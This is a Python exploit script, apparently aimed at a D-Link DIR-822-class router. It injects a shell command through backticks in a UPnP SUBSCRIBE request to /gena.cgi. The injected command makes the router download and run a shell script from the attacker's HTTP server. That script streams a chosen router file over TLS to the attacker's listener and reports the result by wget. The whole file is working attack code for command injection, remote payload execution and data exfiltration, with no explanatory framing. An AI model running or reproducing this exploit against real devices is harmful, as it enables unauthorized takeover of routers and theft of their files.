import sys, os, socket, ssl, threading, time, datetime, argparse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROUTER='192.168.0.1'; PORT=49152; LHOST='192.168.0.250'; LPORT=9443

def make_cert(cert_path, key_path):
    if os.path.exists(cert_path) and os.path.exists(key_path): return
    from cryptography import x509
    from cryptography.x509.oid import NameOID
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subject = issuer = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, 'dir822')])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (x509.CertificateBuilder().subject_name(subject).issuer_name(issuer)
            .public_key(key.public_key()).serial_number(x509.random_serial_number())
            .not_valid_before(now - datetime.timedelta(days=1))
            .not_valid_after(now + datetime.timedelta(days=3650))
            .sign(key, hashes.SHA256()))
    with open(key_path,'wb') as f:
        f.write(key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.TraditionalOpenSSL, serialization.NoEncryption()))
    with open(cert_path,'wb') as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))

def trigger(command):
    s=socket.socket(); s.settimeout(5); s.connect((ROUTER,PORT))
    req=("SUBSCRIBE /gena.cgi?service=`"+command+"` HTTP/1.0\n"
         "Host: %s:%d\n"
         "Callback: <http://%s:34033/ServiceProxy27>\n"
         "NT: upnp:event\n"
         "Timeout: Second-1800\n"
         "Accept-Encoding: gzip, deflate\n"
         "User-Agent: gupnp-universal-cp GUPnP/1.0.2 DLNADOC/1.50\n\n")%(ROUTER,PORT,LHOST)
    s.sendall(req.encode())
    try: resp=s.recv(512)
    except Exception: resp=b''
    s.close(); return resp

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument('--remote', required=True)
    ap.add_argument('--out', required=True)
    ap.add_argument('--timeout', type=float, default=60.0)
    ap.add_argument('--debug', action='store_true')
    ap.add_argument('--size', type=int, default=0)
    a=ap.parse_args()
    base=os.path.dirname(os.path.abspath(__file__))
    cert=os.path.join(base,'tls_cert.pem'); key=os.path.join(base,'tls_key.pem')
    make_cert(cert,key)
    ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert,key)
    try:
        ctx.minimum_version=ssl.TLSVersion.TLSv1
        ctx.maximum_version=ssl.TLSVersion.TLSv1_2
    except Exception as e: print('tls version cfg:',e,file=sys.stderr)
    try: ctx.set_ciphers('ALL:@SECLEVEL=0')
    except Exception as e: print('cipher cfg:',e,file=sys.stderr)

    stop=threading.Event(); done=threading.Event()
    result={'n':0,'err':None,'status':None}
    ls=socket.socket(); ls.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    ls.bind((LHOST,LPORT)); ls.listen(5); ls.settimeout(1.0)

    def serve():
        while not stop.is_set():
            try: conn,addr=ls.accept()
            except socket.timeout: continue
            except Exception as e:
                result['err']='ACCEPT:'+repr(e); break
            if a.debug: print('TCP from',addr,file=sys.stderr,flush=True)
            try:
                conn.settimeout(5)
                tls=ctx.wrap_socket(conn,server_side=True)
            except Exception as e:
                result['err']='TLS:'+repr(e)
                if a.debug: print('TLS ERROR',repr(e),file=sys.stderr,flush=True)
                try: conn.close()
                except: pass
                continue
            if a.debug: print('TLS ok',tls.cipher(),file=sys.stderr,flush=True)
            total=0
            try:
                with open(a.out+'.part','wb') as f:
                    tls.settimeout(a.timeout)
                    while True:
                        try: d=tls.recv(65536)
                        except socket.timeout: break
                        if not d: break
                        f.write(d); total+=len(d)
                        if a.size and total >= a.size:
                            break
                        if a.debug and total // (1024*1024) != (total-len(d)) // (1024*1024):
                            print('recv',total,file=sys.stderr,flush=True)
                os.replace(a.out+'.part',a.out)
            except Exception as e:
                result['err']='RECV:'+repr(e)
                if a.debug: print('RECV ERROR',repr(e),file=sys.stderr,flush=True)
            finally:
                try: tls.close()
                except: pass
            result['n']=total
            done.set()
            break
    threading.Thread(target=serve,daemon=True).start()

    cmd='cat %s | /usr/sbin/openssl s_client -connect %s:%d -quiet > /var/run/tls.log 2>&1' % (a.remote, LHOST, LPORT)
    script = cmd + '; R=$?; wget -O /dev/null "http://%s:8000/R/$R" >/dev/null 2>&1\n' % LHOST
    script_b = script.encode()

    class H(BaseHTTPRequestHandler):
        protocol_version='HTTP/1.1'
        def _send(self,b=b'ok'):
            self.send_response(200); self.send_header('Content-Length',str(len(b))); self.send_header('Connection','close'); self.end_headers(); self.wfile.write(b); self.close_connection=True
        def do_GET(self):
            if a.debug: print('GET',self.path,file=sys.stderr,flush=True)
            if self.path == '/cmd.sh': self._send(script_b); return
            if self.path.startswith('/R/'): result['status']=self.path
            self._send()
        def log_message(self,*x): pass
    hs=ThreadingHTTPServer((LHOST,8000),H); threading.Thread(target=hs.serve_forever,daemon=True).start()
    full_cmd = 'rm -f /var/run/c1.sh; wget -O /var/run/c1.sh http://%s:8000/cmd.sh; sh /var/run/c1.sh < /dev/null' % LHOST
    t0=time.time()
    resp=trigger(full_cmd)
    if a.debug: print('TRIGGER', resp.split(b'\r\n')[0] if resp else b'', 'dt=%.2f'%(time.time()-t0), file=sys.stderr, flush=True)
    done.wait(a.timeout)
    time.sleep(0.4)
    stop.set(); hs.shutdown(); ls.close()
    print('RESULT n=%d err=%s status=%s' % (result['n'], result['err'], result['status']), file=sys.stderr)

if __name__=='__main__': main()
